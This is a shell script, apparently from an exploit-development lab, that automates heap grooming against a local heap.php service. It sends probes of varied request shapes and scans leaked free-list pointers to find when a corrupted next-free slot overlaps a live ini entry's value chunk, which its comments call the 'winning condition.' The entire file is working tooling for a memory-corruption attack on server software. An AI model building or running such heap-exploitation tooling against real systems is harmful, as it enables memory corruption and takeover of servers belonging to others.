#!/bin/sh
# Walk the request-segment free-lists array for a list of exchange shapes and report, per shape,
# which free-list head sits inside the ini value chunk range (0x7ffff7001058 + 0x38*i, i < 26).
# That is the winning condition: the corrupted next-free-slot must point at an ini entry's own
# value chunk, so the following allocation overlaps a live ini entry.
#
#   sh tmp/lab/flscan.sh 26 "24 25 26 27" [OUTFILE]
#   env PORT (8137), CKFILE (tmp/lab/ck-v5.hex), Q (free-lists window), TLS (empty = plain HTTP)
set -eu
ROOT=$(pwd)
GROOM=${1:-26}
LENS=${2:-"24 25 26 27 28 29 30 31"}
OUT=${3:-tmp/lab/flscan.txt}
PORT=${PORT:-8137}
CKFILE=${CKFILE:-$ROOT/tmp/lab/ck-v5.hex}
WINLOW=${WINLOW:-0x7ffff7001058}
WINHIGH=${WINHIGH:-0x7ffff7001680}
Q=${Q:-7ffff7000080:120}
CK=$(tr -d '\n\r ' < "$CKFILE")
: > "$OUT"
for L in $LENS; do
    PORT="$PORT" CK="$CK" OUT="tmp/lab/fls-$GROOM-$L" TLS="${TLS:-}" \
        PPATH="/heap.php?q=$Q" SHAPE="-ckgroom $GROOM -cklen $L" \
        sh "$ROOT/tmp/lab/oneprobe.sh" > "tmp/lab/fls-$GROOM-$L.txt" 2>&1 || true
    hits=$(awk -v lo="$WINLOW" -v hi="$WINHIGH" '$1=="Q"{
              v=strtonum("0x" $3)
              if (v>=strtonum(lo) && v<=strtonum(hi)) printf "%s=%s ", substr($2,7), $3
          }' "tmp/lab/fls-$GROOM-$L.txt" 2>/dev/null | tr -s ' ')
    head=$(grep -m1 '^Q 7ffff7000098' "tmp/lab/fls-$GROOM-$L.txt" 2>/dev/null | awk '{print $3}')
    printf "g%-3s L%-3s head98=%-16s %s\n" "$GROOM" "$L" "${head:-none}" "$hits" >> "$OUT"
done
echo "FLSCANDONE" >> "$OUT"
cat "$OUT"
